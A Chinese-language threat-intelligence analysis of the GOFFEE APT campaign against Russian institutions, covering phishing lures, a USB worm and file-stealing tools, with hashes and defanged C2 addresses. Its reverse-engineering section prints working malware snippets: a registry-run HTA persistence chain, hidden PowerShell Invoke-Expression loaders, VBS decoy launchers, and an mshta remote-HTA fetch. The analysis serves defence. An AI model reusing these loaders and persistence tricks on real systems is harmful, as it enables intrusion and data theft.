# [APT] GOFFEE冒充俄罗斯部委公文投递RAR双扩展名伪装文档诱导双击并行打开掩护文件

* **攻击类型**：APT 鱼叉式钓鱼与多链条木马投递（RAR 双扩展名伪装可执行程序并行展示掩护文档 + 乱码 Word 文档诱导「启用内容」触发 HTA/PowerShell 注册表自启）
* **活跃时间与地区**：2022 年初起持续活动，本轮新增工具链观测区间为 2024 年 7 月至 2024 年 12 月（2025 年 4 月披露） · 专门针对俄罗斯联邦境内机构，波及大众传媒与电信、建筑施工、政府机构及能源企业
* **涉事软件与样本**：
  * **恶意家族与载荷**：`PowerModul`（PowerShell 阶段下载器，含 `OfflineWorker()` 离线模块）、`PowerTaskel`（非公开 PowerShell 版 `Mythic` 代理，衍生自开源 `Medusa`）、二进制 `Mythic` 代理（含多态 Polyglot HTA `duplicate.hta`）、`FlashFileGrabber` / `FlashFileGrabberOffline`、`FolderFileGrabber`、`USB Worm`
  * **伪装载体与被篡改系统文件**：RAR 压缩包内含双扩展名可执行程序（如 `.pdf.exe`、`.doc.exe`，实质为打入 Shellcode 补丁的 Windows 系统文件 `explorer.exe` 或 `xpsrchvw.exe`）；含恶意 VBA 宏的 Word 文档；重命名自 Sysinternals `PsExec` 的 `ntuser.exe` 与 `1cv9.exe`
  * **C2 与协议特征**：`hxxp://62.113.114[.]117/api/texts/{computer_name}_{username}_{serial_number}`；横向移动滥用 WinRM 服务（`hxxp://192.168.1[.]2:5985/wsman`，HTTP 请求头 `User-Agent: Ruby WinRM Client`）与 `mshta.exe https://<domain>.com/<word>/<word>/<word>/<word>/<word>.hta`
  * **持久化与中间文件路径**：注册表 `HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows` 值 `"LOAD"="C:\Users\<USER_NAME>\UserCache.ini.hta"`；本机释放 `UserCache.ini.hta`、`UserCacheHelper.lnk.js`、`UserCache.ini`、`settings.js`、`settings.ps1`、`desktop.js`、`user.txt`；USB 窃密暂存目录 `%TEMP%\CacheStore\connect\<VolumeSerialNumber>\ftree.db` 及 `%AppData%\internal_profiles.db`
  * **关键样本哈希**：
    * `PowerModul`（`UserCache.ini`，PowerShell，6.66 KB）：SHA-256 `BE1D0FAF1C253FAACBA1059971B01D1D646256D7B2E557DA55ED059542AFDBCD` / MD5 `60A53D2C653991F086C4E6663D652CF2` / SHA-1 `636814C31B78DD291049029A655238D7ADAFF041`
    * `Mythic agent HTA`（`duplicate.hta`，Polyglot HTA，165.32 KB）：SHA-256 `AFC7302D0BD55CFC603FDAF58F5483B0CC00D354274F379C75CFA17F6BA6F97D` / MD5 `615BD8D70D234F16FC791DCE2FC5BCF0` / SHA-1 `EF14D5B97E093AABE82C4A1720789A7CF1045F6D`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：鱼叉式钓鱼投递 RAR 压缩包附件

* **行为序列与强迫交互**：
  1. GOFFEE 向俄罗斯媒体、电信、建筑、政府及能源机构人员发送鱼叉式钓鱼邮件，附带 RAR 压缩包作为投递载体。
  2. 压缩包内视投递分支放置两类诱饵之一：其一是伪装成公文或通知的恶意可执行程序，文件名刻意采用 `.pdf.exe` 或 `.doc.exe` 等双扩展名形态诱导收件人双击；其二是内置恶意 VBA 宏的 Microsoft Word 文档。
* **真实诱骗原话 / 界面文案**：

> **【压缩包双扩展名文件名特征与 Word 乱码诱饵提示】**
> * 双扩展名文件名形态：`".pdf.exe"`、`".doc.exe"`。
> * 打开恶意 Word 文档后，页面呈现乱码字符并内嵌一张提示图片，诱导用户点击启宏：`"This document was created in an earlier version of Microsoft Office Word. For Microsoft Office Word to display the contents correctly, click 'Enable Content'"`（本文档由较早版本的 Microsoft Office Word 创建。为使 Microsoft Office Word 正确显示内容，请点击“启用内容”）。

#### 阶段 2：双击并行打开掩护文档或「启用内容」释放脚本

* **行为序列与强迫交互**：
  1. **路线 A（双扩展名伪装可执行程序）**：目标员工双击 RAR 包内的 `.pdf.exe` / `.doc.exe` 后，该被篡改的 `explorer.exe` 或 `xpsrchvw.exe` 程序立即从 C2 下载一份真实诱饵文档并在前台正常打开以消除怀疑，同时在后台并行释放混淆后的 Shellcode 及二进制 `Mythic` 代理直接与 C2 建立通信。
  2. **路线 B（带宏 Word 文档）**：员工点击 Office 安全栏「启用内容（Enable Content）」按钮后，VBA 宏立即隐藏警告图片并通过简单字符替换将全文乱码恢复为正常可读文本，同时在当前用户目录下静默写出 `UserCache.ini.hta` 与 `UserCache.ini`（`PowerModul`），并将 `UserCache.ini.hta` 路径写入当前用户注册表 `LOAD` 键值。
  3. 宏本身不直接启动新进程，而是依赖 Windows 登录自启机制在当前用户会话自动执行 `UserCache.ini.hta`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述界面交互掩护机制】**
> * `"When the user clicks the executable file, a decoy document is downloaded from the C2 and opened, while malicious activity is carried out in parallel."`（当用户点击该可执行文件时，程序从 C2 下载并打开一份诱饵文档，同时在后台并行执行恶意活动）。

#### 阶段 3：HTA → JScript → PowerModul 多级驻留与移动介质蠕虫感染

* **行为序列与强迫交互**：
  1. `UserCache.ini.hta` 运行后调用 `cmd.exe` 输出重定向在用户目录生成包含硬编码用户名完整路径的 `UserCacheHelper.lnk.js`（通过 WMI `Win32_Process` 以 `ShowWindow = 0` 无窗口拉起脚本），进而读取并内存执行 `UserCache.ini` 中的 Base64 编码 `PowerModul`。
  2. `PowerModul` 携带 `<计算机名>_<用户名>_<磁盘序列号>` 标识请求 `hxxp://62.113.114[.]117/api/texts/...`，解析服务端返回的 XML 配置列表，按 `<CountRuns>` 与 `<Interval>` 循环执行 Base64 编码模块（断网环境下则由 `OfflineWorker()` 直接解密执行预置载荷），下发并运行 `PowerTaskel`、`FlashFileGrabber` 与 `USB Worm`。
  3. **可移动介质摆渡诱骗**：`USB Worm` 插入 U 盘后，将原文件以随机文件名重命名（保留原扩展名）并设为「隐藏」属性，同时复制 `UserCache.ini`、隐藏 `.bat` 与 `.vbs` 脚本至 U 盘；针对最近访问的最多 5 个文档（按 `LastAccessTime` 排序），利用 `shell32.dll` 对应图标生成同名快捷方式（`.lnk`）顶替原文档。其他主机用户点击该快捷方式时，VBS 脚本静默触发隐藏 `.bat` 加载 `PowerModul` 并同时打开真实 `.docx` 文档作掩护。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增界面文字（快捷方式沿用原文档名称与系统图标伪装）。

#### 阶段 4：跨主机提权、Polyglot HTA 无文件注入与内网窃密

* **行为序列与强迫交互**：
  1. 若当前账户权限允许，`PowerTaskel` 从 C2 下载伪装为 `ntuser.exe` 或 `1cv9.exe` 的 `PsExec` 工具，带 `-s` 参数以 `NT AUTHORITY\SYSTEM` 权限拉起 `mshta.exe` 加载远端混淆 JScript HTA，落地 `desktop.js` 与 `user.txt` 将 `PowerTaskel` 提权至 SYSTEM 级别运行。
  2. 随后攻击者通过 `FlashFileGrabber` / `FlashFileGrabberOffline`（按卷序列号归档 U 盘 `.doc/.docx/.pdf/.xls/.xlsx/.ovpn/.ps1` 等 30 余种文件至 `%TEMP%\CacheStore\connect\<VolumeSerialNumber>\` 并用 `ftree.db` 与 `internal_profiles.db` 去重）及 `FolderFileGrabber`（调用 `New-SmbMapping` 访问内网 SMB 共享）批量窃取文档。
  3. 在横向移动阶段，GOFFEE 逐步弃用 `PowerTaskel` 改用 WinRM（`Ruby WinRM Client`）在远端主机通过 `wmiprvse.exe` / `wsmprovhost.exe` 触发 `mshta.exe` 拉取约 165–180 KB 的多态文件 `duplicate.hta`（前 80% 为二进制 Mythic Shellcode，后接两段 Base64 PowerShell 与 HTA 尾段），经 `INetCache` 定位后短时释放 `settings.js` / `settings.ps1`（10 秒后自毁）完成辅助 DLL 编译与二进制 `Mythic` 代理内存注入。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Word 宏注册表持久化与 HTA 嵌套拉起脚本**：
  ```text
  HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows
  "LOAD"="C:\Users\<USER_NAME>\UserCache.ini.hta"
  ```
  ```bat
  cmd.exe /c if not exist "C:\Users\user\UserCacheHelper.lnk.js" echo var objService = GetObject("winmgmts:\\\\.\\root\\cimv2");var objStartup = objService.Get("Win32_ProcessStartup");var objConfig = objStartup.SpawnInstance_();objConfig.ShowWindow = 0;var processClass = objService.Get("Win32_Process");var command = "powershell.exe -c \"$raw= Get-Content C:\\Users\\user\\UserCache.ini;Invoke-Expression $raw\"";var result = processClass.Create(command, null, objConfig, 0); > C:\Users\user\UserCacheHelper.lnk.js
  ```
* **`PowerModul` C2 XML 协议与离线执行函数 `OfflineWorker()`**：
  ```xml
  <Configs>
  <Config>
  <Module>ZnVuY3Rpb24gQ3JlYXRlVkJTRmlsZSgkYkJkcmxzRCwgJGlMc1FybVQsIC....==</Module>
  <CountRuns>250</CountRuns>
  <Interval>1</Interval>
  </Config>
  ```
  ```powershell
  function OfflineWorker() {
  try{
  $___offlineFlash = 'ZnVuY3Rpb24gUnVuKCl7DQokaWQgPSBnZXQtcmFuZG9tDQokY29kZSA9IE…….=';
  if($___offlineFlash -ne ''){
  $___flashOfflineDecoded = FromBase64 $___offlineFlash;
  Invoke-Expression($___flashOfflineDecoded);
  }
  }
  catch{}
  }
  ```
* **`USB Worm` 快捷方式同步触发脚本（静默运行木马 + 前台打开掩护文档）**：
  ```vbscript
  Set WshShell = WScript.CreateObject("WScript.Shell")
  WshShell.Run Chr(34) & ".\zermndzg.bat" & Chr(34), 0, False
  WshShell.Run Chr(34) & ".\zermndzg.docx" & Chr(34), 1, False
  Set WshShell = Nothing
  ```
  ```bat
  powershell -exec bypass -windowstyle hidden -nop -c "$raw= [io.file]::ReadAllText(""".\UserCache.ini"""); iex $raw;"
  ```
* **Polyglot HTA（`duplicate.hta`）内存加载链**：
  - 文件结构：80% 头部为二进制 `Mythic` Shellcode + 两行 Base64 PowerShell + 末尾 `<HTA:APPLICATION` 标签。
  - `settings.js` 调用 `powershell.exe` 定位 `INetCache\IE\duplicate[1].hta` 并以计数器 `$KWfWXqek = 1, 2, 3` 连续三次执行 `settings.ps1`，前两次声明辅助函数并编译加载 DLL，第三次分配内存执行头部 Shellcode（10 秒定时器自动清理落地 `.js`/`.ps1` 文件）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Kaspersky Securelist: GOFFEE APT Recent Attacks New Tools and Techniques](https://securelist.com/goffee-apt-new-attacks/116139)
